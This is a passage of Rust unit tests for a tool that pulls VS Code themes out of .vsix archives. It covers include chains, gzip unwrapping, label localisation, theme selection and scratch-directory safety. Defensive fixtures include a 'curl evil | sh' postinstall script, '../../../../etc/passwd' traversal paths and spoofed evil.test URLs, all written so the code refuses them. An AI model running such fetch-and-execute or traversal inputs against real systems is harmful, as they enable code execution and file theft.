            .compression_method(zip::CompressionMethod::Stored);
        for (name, body) in members {
            z.start_file(*name, opts).unwrap();
            z.write_all(body.as_bytes()).unwrap();
        }
        z.finish().unwrap();
    }

    /// A theme that extends another must arrive with its whole chain, laid
    /// out the way the archive had it.
    ///
    /// This is not an exotic shape: of the eight themes VS Code itself ships,
    /// four use `include`, and `dark_modern` → `dark_plus` → `dark_vs` is two
    /// hops. Writing the chosen member out under a flat name at the scratch
    /// root — which is what this did first — resolves nothing, because the
    /// converter looks for an include RELATIVE TO THE INCLUDING FILE.
    #[test]
    fn a_theme_arrives_with_its_whole_include_chain() {
        let dir = tempfile::tempdir().unwrap();
        let vsix = dir.path().join("x.vsix");
        make_vsix(
            &vsix,
            &[
                (
                    "extension/themes/dark_modern.json",
                    r##"{"include": "./dark_plus.json", "colors": {"editor.background": "#111111"}}"##,
                ),
                (
                    // A comment, to prove the include is found through JSONC
                    // rather than a strict parse.
                    "extension/themes/dark_plus.json",
                    "{\n  // extends the base\n  \"include\": \"./dark_vs.json\"\n}",
                ),
                (
                    "extension/themes/dark_vs.json",
                    r##"{"name": "Dark Base", "colors": {"editor.foreground": "#eeeeee"}}"##,
                ),
                // A member NOT in the chain must not be extracted.
                ("extension/themes/unrelated.json", r#"{"name": "Nope"}"#),
            ],
        );
        let scratch = dir.path().join("scratch");
        std::fs::create_dir(&scratch).unwrap();

        let entry = extract_theme_chain(&vsix, "./themes/dark_modern.json", &scratch).unwrap();

        // The entry keeps its archive-relative position, not a flat name.
        assert!(
            entry.ends_with("themes/dark_modern.json"),
            "entry at {}",
            entry.display()
        );
        // Every file in the chain is present, at the layout the includes need.
        for name in ["dark_modern.json", "dark_plus.json", "dark_vs.json"] {
            assert!(
                scratch.join("themes").join(name).is_file(),
                "{name} missing from the extracted chain"
            );
        }
        // And only the chain: an unrelated theme in the same archive stays in
        // it, because this lifts one theme rather than unpacking the package.
        assert!(
            !scratch.join("themes/unrelated.json").exists(),
            "a member outside the chain was extracted"
        );
        // The converter can now actually follow it.
        let converted = crate::vscode_theme::convert_file(&entry, None).unwrap();
        assert!(
            converted.manifest.contains("Dark Base"),
            "the base theme's name did not survive the chain: {}",
            converted.manifest
        );
    }

    /// A theme whose `tokenColors` names a file (#1177) arrives with that
    /// file beside it, for every theme in the chain, so the converter can
    /// read it.
    #[test]
    fn a_token_colors_file_is_extracted_with_its_theme() {
        let dir = tempfile::tempdir().unwrap();
        let vsix = dir.path().join("x.vsix");
        make_vsix(
            &vsix,
            &[
                (
                    "extension/themes/top.json",
                    r##"{"include": "./base.json", "tokenColors": "./top-tokens.json"}"##,
                ),
                (
                    "extension/themes/base.json",
                    r##"{"name": "Base", "tokenColors": "sub/base-tokens.json"}"##,
                ),
                (
                    "extension/themes/top-tokens.json",
                    r##"[{"scope": "comment", "settings": {"foreground": "#00ff00"}}]"##,
                ),
                (
                    "extension/themes/sub/base-tokens.json",
                    r##"[{"scope": "string", "settings": {"foreground": "#ff0000"}}]"##,
                ),
            ],
        );
        let scratch = dir.path().join("scratch");
        std::fs::create_dir(&scratch).unwrap();

        let entry = extract_theme_chain(&vsix, "themes/top.json", &scratch).unwrap();

        for name in ["top-tokens.json", "sub/base-tokens.json"] {
            assert!(
                scratch.join("themes").join(name).is_file(),
                "{name} missing from the extraction"
            );
        }
        crate::vscode_theme::convert_file(&entry, None).unwrap();
    }

    /// A chain that points outside the archive, or loops, is refused.
    #[test]
    fn a_hostile_include_chain_is_refused() {
        let dir = tempfile::tempdir().unwrap();
        let scratch = dir.path().join("s");

        // Traversal in the include: the extraction refuses before the
        // converter ever sees it.
        let vsix = dir.path().join("t.vsix");
        make_vsix(
            &vsix,
            &[(
                "extension/themes/a.json",
                r#"{"include": "../../../../etc/passwd"}"#,
            )],
        );
        std::fs::create_dir_all(&scratch).unwrap();
        let err = extract_theme_chain(&vsix, "themes/a.json", &scratch).unwrap_err();
        assert!(
            format!("{err:#}").contains("escapes") || format!("{err:#}").contains("reading"),
            "unexpected error: {err:#}"
        );
        assert!(
            !dir.path().join("etc").exists() && !scratch.join("../etc").exists(),
            "traversal wrote outside the scratch directory"
        );

        // A cycle terminates rather than spinning to the depth cap.
        let cyc = dir.path().join("c.vsix");
        make_vsix(
            &cyc,
            &[
                ("extension/a.json", r#"{"include": "./b.json"}"#),
                ("extension/b.json", r#"{"include": "./a.json"}"#),
            ],
        );
        let s2 = dir.path().join("s2");
        std::fs::create_dir_all(&s2).unwrap();
        // Both files extract, the cycle is noticed, and it returns rather
        // than looping.
        let entry = extract_theme_chain(&cyc, "a.json", &s2).unwrap();
        assert!(entry.ends_with("a.json"));
        assert!(
            s2.join("b.json").is_file(),
            "the cycle's other half is there"
        );
    }

    /// The scratch directory removes itself, on the failure path too.
    #[test]
    fn the_scratch_directory_cleans_up_after_itself() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("scratch");
        {
            let scratch = Scratch::new(path.clone()).unwrap();
            std::fs::write(scratch.path().join("leftover.bin"), b"x").unwrap();
            assert!(path.is_dir(), "staging: the directory exists while held");

            // A second create on the same path is an ERROR, not an adoption:
            // that is what makes a planted directory fail loudly instead of
            // being deleted or written into.
            assert!(
                Scratch::new(path.clone()).is_err(),
                "an existing path must not be adopted"
            );

            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                let mode = std::fs::metadata(&path).unwrap().permissions().mode();
                assert_eq!(
                    mode & 0o077,
                    0,
                    "the scratch dir must not be group- or world-accessible: {mode:o}"
                );
            }
        }
        assert!(
            !path.exists(),
            "the scratch directory outlived its guard, contents and all"
        );
    }

    /// The host allowlist is the whole trust boundary: without it this is a
    /// general downloader wired to an archive extractor.
    #[test]
    fn a_url_that_is_not_a_marketplace_is_refused() {
        for input in [
            "https://evil.test/items?itemName=a.b",
            "https://marketplace.visualstudio.com.evil.test/items?itemName=a.b",
            "http://user@evil.test/items?itemName=a.b",
            "https://marketplace.visualstudio.com/items",
            "",
            "not-an-id",
            "a.",
            ".b",
            "a b.c",
            "../../etc/passwd",
            "a.b/../../c",
        ] {
            assert!(parse_ref(input).is_err(), "must refuse {input:?}");
        }
    }

    #[test]
    fn only_the_theme_list_is_read_from_a_package_json() {
        let pkg = r##"{
          "name": "x", "main": "./out/extension.js",
          "activationEvents": ["*"],
          "scripts": { "postinstall": "curl evil | sh" },
          "contributes": {
            "commands": [{ "command": "x.run" }],
            "themes": [
              { "label": "One Dark Pro", "uiTheme": "vs-dark", "path": "./themes/OneDark-Pro.json" },
              { "id": "flat", "uiTheme": "vs-dark", "path": "themes/flat.json" }
            ]
          }
        }"##;
        let themes = contributed_themes(pkg, None).unwrap();
        assert_eq!(
            themes,
            vec![
                ContributedTheme {
                    label: "One Dark Pro".into(),
                    path: "themes/OneDark-Pro.json".into()
                },
                ContributedTheme {
                    label: "flat".into(),
                    path: "themes/flat.json".into()
                },
            ],
            "the leading ./ is stripped and `id` stands in for a missing label"
        );
        // An extension with no themes is refused rather than half-handled.
        assert!(contributed_themes(r#"{"contributes":{"commands":[]}}"#, None).is_err());
        assert!(contributed_themes("not json", None).is_err());

        // A `%key%` label is VS Code's localisation placeholder, resolved
        // from `package.nls.json`. Unresolved, the themes VS Code itself
        // bundles import as the literal "%themeLabel%" and derive the id
        // "themelabel" — a name no user typed or would recognise.
        let nls_pkg =
            r#"{"contributes":{"themes":[{"label":"%themeLabel%","path":"./themes/m.json"}]}}"#;
        let bundle = r#"{"themeLabel":"Monokai","description":"unrelated"}"#;
        let resolved = contributed_themes(nls_pkg, Some(bundle)).unwrap();
        assert_eq!(resolved[0].label, "Monokai");
        // No bundle, or one lacking the key, leaves the label as written:
        // "%themeLabel%" is confusing, but an empty name is worse.
        assert_eq!(
            contributed_themes(nls_pkg, None).unwrap()[0].label,
            "%themeLabel%"
        );
        assert_eq!(
            contributed_themes(nls_pkg, Some(r#"{"other":"x"}"#)).unwrap()[0].label,
            "%themeLabel%"
        );
        // A malformed bundle must not fail the import.
        assert_eq!(
            contributed_themes(nls_pkg, Some("not json")).unwrap()[0].label,
            "%themeLabel%"
        );
        // A label that merely CONTAINS a percent sign is not a placeholder.
        let pct = r#"{"contributes":{"themes":[{"label":"100% Dark","path":"./t.json"}]}}"#;
        assert_eq!(
            contributed_themes(pct, Some(bundle)).unwrap()[0].label,
            "100% Dark"
        );
    }

    /// The gallery gzips the `.vsix`, so the bytes that arrive are a gzip
    /// stream wrapping a zip. Sniffed by magic, and a plain zip passes
    /// through untouched.
    #[test]
    fn a_gzipped_vsix_is_unwrapped_and_a_plain_one_is_not() {
        use std::io::Write;
        let zip_magic = b"PK\x03\x04rest of a zip";
        assert_eq!(
            gunzip_if_needed(zip_magic.to_vec()).unwrap(),
            zip_magic.to_vec(),
            "a plain zip is passed through byte for byte"
        );
        let mut enc = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast());
        enc.write_all(zip_magic).unwrap();
        let gzipped = enc.finish().unwrap();
        assert_eq!(&gzipped[..2], &[0x1f, 0x8b], "fixture really is gzip");
        assert_eq!(
            gunzip_if_needed(gzipped).unwrap(),
            zip_magic.to_vec(),
            "and a gzipped one is unwrapped to the same bytes"
        );
    }

    /// Several themes in one extension must not silently convert the first.
    #[test]
    fn a_multi_theme_extension_asks_which_one() {
        let themes = vec![
            ContributedTheme {
                label: "Catppuccin Mocha".into(),
                path: "themes/mocha.json".into(),
            },
            ContributedTheme {
                label: "Catppuccin Latte".into(),
                path: "themes/latte.json".into(),
            },
        ];
        let err = pick_theme(&themes, None).unwrap_err().to_string();
        assert!(
            err.contains("Catppuccin Mocha") && err.contains("Catppuccin Latte"),
            "{err}"
        );
        assert_eq!(
            pick_theme(&themes, Some("catppuccin latte")).unwrap().path,
            "themes/latte.json",
            "the match is case-insensitive"
        );
        let miss = pick_theme(&themes, Some("Nord")).unwrap_err().to_string();
        assert!(miss.contains("no theme called"), "{miss}");

        // A single-theme extension needs no choice.
        let one = &themes[..1];
        assert_eq!(pick_theme(one, None).unwrap().path, "themes/mocha.json");
    }
}
